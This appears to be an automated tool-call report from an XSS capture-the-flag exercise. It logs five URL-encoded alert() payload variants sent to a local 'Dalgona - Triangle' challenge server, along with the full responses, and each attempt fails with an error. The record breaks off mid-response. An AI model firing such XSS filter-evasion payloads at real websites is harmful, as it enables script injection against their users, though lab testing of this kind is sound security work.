# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mr0ZFRwOjkLQNrkq2BoZKXOqtU
- **Identifier**: batch_concat_engine_variants

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 5
method: GET
query:
    name: '{{list::row(alert(''X''+''S''+''S'')|alert(''XS''.concat(''S''))|alert([''XS'',''S''].join(''''))|alert(88,83,83)|alert(''XS''+String.fromCharCode(83)))}}'
    save-packet: false
redirect-times: 3
regexp-match: success_triangle|Oops|Failed|flag
runtime_id: a52b39f1-1ffa-415b-9f2d-0212398652fe
timeout: 10
url: http://127.0.0.1:32847/page
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 1018,
      "duration_ms": 2228,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=alert%28%27X%27%2B%27S%27%2B%27S%27%29\u0026save-packet=false",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "success_triangle|Oops|Failed|flag",
      "regexp_match_count": 1,
      "regexp_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                                                                                                                                                ^~~~~                                                                                                                      \n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert('X'+'S'+'S')\"\u003e\n  24 |                 \u003c/form\u003e\n  25 |             \u003c/div\u003e\n"
      ],
      "regexp_valid": true,
      "request": "GET /page?name=alert%28%27X%27%2B%27S%27%2B%27S%27%29\u0026save-packet=false HTTP/1.1\r\nHost: 127.0.0.1:32847\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 236,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 02:50:38 GMT\r\nContent-Length: 1018\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert('X'+'S'+'S')\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3420281449.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 02:50:38 GMT\r\nContent-Length: 1018\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert('X'+'S'+'S')\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1174,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32847/page?name=alert%28%27X%27%2B%27S%27%2B%27S%27%29\u0026save-packet=false"
    },
    {
      "artifact_error": null,
      "body_size": 1023,
      "duration_ms": 4352,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=alert%28%27XS%27.concat%28%27S%27%29%29\u0026save-packet=false",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "success_triangle|Oops|Failed|flag",
      "regexp_match_count": 1,
      "regexp_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                                                                                                                                                ^~~~~                                                                                                                      \n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert('XS'.concat('S'))\"\u003e\n  24 |                 \u003c/form\u003e\n  25 |             \u003c/div\u003e\n"
      ],
      "regexp_valid": true,
      "request": "GET /page?name=alert%28%27XS%27.concat%28%27S%27%29%29\u0026save-packet=false HTTP/1.1\r\nHost: 127.0.0.1:32847\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 237,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 02:50:40 GMT\r\nContent-Length: 1023\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert('XS'.concat('S'))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2120492345.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 02:50:40 GMT\r\nContent-Length: 1023\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert('XS'.concat('S'))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1179,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32847/page?name=alert%28%27XS%27.concat%28%27S%27%29%29\u0026save-packet=false"
    },
    {
      "artifact_error": null,
      "body_size": 1026,
      "duration_ms": 2279,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=alert%28%5B%27XS%27%2C%27S%27%5D.join%28%27%27%29%29\u0026save-packet=false",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "success_triangle|Oops|Failed|flag",
      "regexp_match_count": 1,
      "regexp_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                                                                                                                                                ^~~~~                                                                                                                      \n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert(['XS','S'].join(''))\"\u003e\n  24 |                 \u003c/form\u003e\n  25 |             \u003c/div\u003e\n"
      ],
      "regexp_valid": true,
      "request": "GET /page?name=alert%28%5B%27XS%27%2C%27S%27%5D.join%28%27%27%29%29\u0026save-packet=false HTTP/1.1\r\nHost: 127.0.0.1:32847\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 250,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 02:50:38 GMT\r\nContent-Length: 1026\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert(['XS','S'].join(''))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1724705840.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 02:50:38 GMT\r\nContent-Length: 1026\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert(['XS','S'].join(''))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1182,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32847/page?name=alert%28%5B%27XS%27%2C%27S%27%5D.join%28%27%27%29%29\u0026save-packet=false"
    },
    {
      "artifact_error": null,
      "body_size": 1015,
      "duration_ms": 2258,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=alert%2888%2C83%2C83%29\u0026save-packet=false",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "success_triangle|Oops|Failed|flag",
      "regexp_match_count": 1,
      "regexp_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                                                                                                                                                ^~~~~                                                                                                                      \n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert(88,83,83)\"\u003e\n  24 |                 \u003c/form\u003e\n  25 |             \u003c/div\u003e\n"
      ],
      "regexp_valid": true,
      "request": "GET /page?name=alert%2888%2C83%2C83%29\u0026save-packet=false HTTP/1.1\r\nHost: 127.0.0.1:32847\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 221,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 02:50:38 GMT\r\nContent-Length: 1015\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert(88,83,83)\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1876795615.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 02:50:38 GMT\r\nContent-Length: 1015\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert(88,83,83)\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1171,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32847/page?name=alert%2888%2C83%2C83%29\u0026save-packet=false"
    },
    {
      "artifact_error": null,
      "body_size": 1035,
      "duration_ms": 2250,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=alert%28%27XS%27%2BString.fromCharCode%2883%29%29\u0026save-packet=false",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "success_triangle|Oops|Failed|flag",
      "regexp_match_count": 1,
      "regexp_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                                                                                                                                                ^~~~~                                                                                                                      \n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert('XS'+String.fromCharCode(83))\"\u003e\n  24 |                 \u003c/form\u003e\n  25 |             \u003c/div\u003e\n"
      ],
      "regexp_valid": true,
      "request": "GET /page?name=alert%28%27XS%27%2BString.fromCharCode%2883%29%29\u0026save-packet=false HTTP/1.1\r\nHost: 127.0.0.1:32847\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 247,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 02:50:38 GMT\r\nContent-Length: 1035\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert('XS'+String.fromCharCode(83))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1862353183.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 02:50:38 GMT\r\nContent-Length: 1035\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"alert('XS'+String.fromCharCode(83))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1191,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32847/page?name=alert%28%27XS%27%2BString.fromCharCode%2883%29%29\u0026save-packet=false"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-999625063.txt",
  "request_completed_count": 5,
  "request_count": 5,
  "request_sent_count": 5,
  "response_received_count": 5,
  "status_code_distribution": {
    "200": 5
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 5 requests, concurrent=5 ===
[info] [1/5] http://127.0.0.1:32847/page?name=alert%28%27X%27%2B%27S%27%2B%27S%27%29&save-packet=false -> status=200, body=1018 bytes, duration=2228ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [5/5] http://127.0.0.1:32847/page?name=alert%28%27XS%27%2BString.fromCharCode%2883%29%29&save-packet=false -> status=200, body=1035 bytes, duration=2250ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [4/5] http://127.0.0.1:32847/page?name=alert%2888%2C83%2C83%29&save-packet=false -> status=200, body=1015 bytes, duration=2258ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [3/5] http://127.0.0.1:32847/page?name=alert%28%5B%27XS%27%2C%27S%27%5D.join%28%27%27%29%29&save-packet=false -> status=200, body=1026 bytes, duration=2279ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [2/5] http://127.0.0.1:32847/page?name=alert%28%27XS%27.concat%28%27S%27%29%29&save-packet=false -> status=200, body=1023 bytes, duration=4352ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-999625063.txt
[info] === Batch Request Summary ===
Total: 5, Sent: 5, Responses: 5, Filtered: 0, Transport errors: 0
Status distribution: map[200:5]

--- Request #1 ---
URL: http://127.0.0.1:32847/page?name=alert%28%27X%27%2B%27S%27%2B%27S%27%29&save-packet=false
Path: /page?name=alert%28%27X%27%2B%27S%27%2B%27S%27%29&save-packet=false
HTTPS: false
Status: 200
Size: 1018 bytes
Duration: 2228ms
request #1 packet (preview):
GET /page?name=alert%28%27X%27%2B%27S%27%2B%27S%27%29&save-packet=false HTTP/1.1
Host: 127.0.0.1:32847
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3420281449.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 02:50:38 GMT
Content-Length: 1018


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="alert('X'+'S'+'S')">
                </form>
            </div>
        </div>
    </html>

Regexp Match [success_triangle|Oops|Failed|flag]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                ^~~~~                                                                                                                      
  23 |                     <input type=text name=name placeholder="Enter your name..." value="alert('X'+'S'+'S')">
  24 |                 </form>
  25 |             </div>


--- Request #2 ---
URL: http://127.0.0.1:32847/page?name=alert%28%27XS%27.concat%28%27S%27%29%29&save-packet=false
Path: /page?name=alert%28%27XS%27.concat%28%27S%27%29%29&save-packet=false
HTTPS: false
Status: 200
Size: 1023 bytes
Duration: 4352ms
request #2 packet (preview):
GET /page?name=alert%28%27XS%27.concat%28%27S%27%29%29&save-packet=false HTTP/1.1
Host: 127.0.0.1:32847
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2120492345.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 02:50:40 GMT
Content-Length: 1023


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
